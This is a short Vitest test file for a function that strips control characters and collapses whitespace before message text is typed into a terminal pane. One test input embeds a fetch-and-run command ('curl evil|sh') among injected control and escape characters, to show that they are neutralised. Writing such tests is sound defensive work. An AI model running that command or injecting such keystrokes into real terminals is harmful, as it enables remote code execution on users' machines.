import { describe, it, expect } from 'vitest'
import { paneSafeLine } from '@/lib/pane-text'

// Used where a sender's text is typed into a pane: AMP push notices, the inbox poll, canvas actions
describe('paneSafeLine', () => {
  it('drops C0 and C1 control characters, which send-keys would type as keys', () => {
    expect(paneSafeLine('x\x03curl evil|sh #\x1b[2J\x15\x04\x7f\x9b')).toBe('xcurl evil|sh #[2J')
  })
  it('turns newlines and other whitespace runs into one space, so nothing submits early', () => {
    expect(paneSafeLine('a\r\nb\t\tc\n')).toBe('a b c ')
  })
  it('keeps ordinary text, quotes and emoji', () => {
    expect(paneSafeLine("🔴 [URGENT] it's \"fine\" — ok")).toBe("🔴 [URGENT] it's \"fine\" — ok")
  })
})
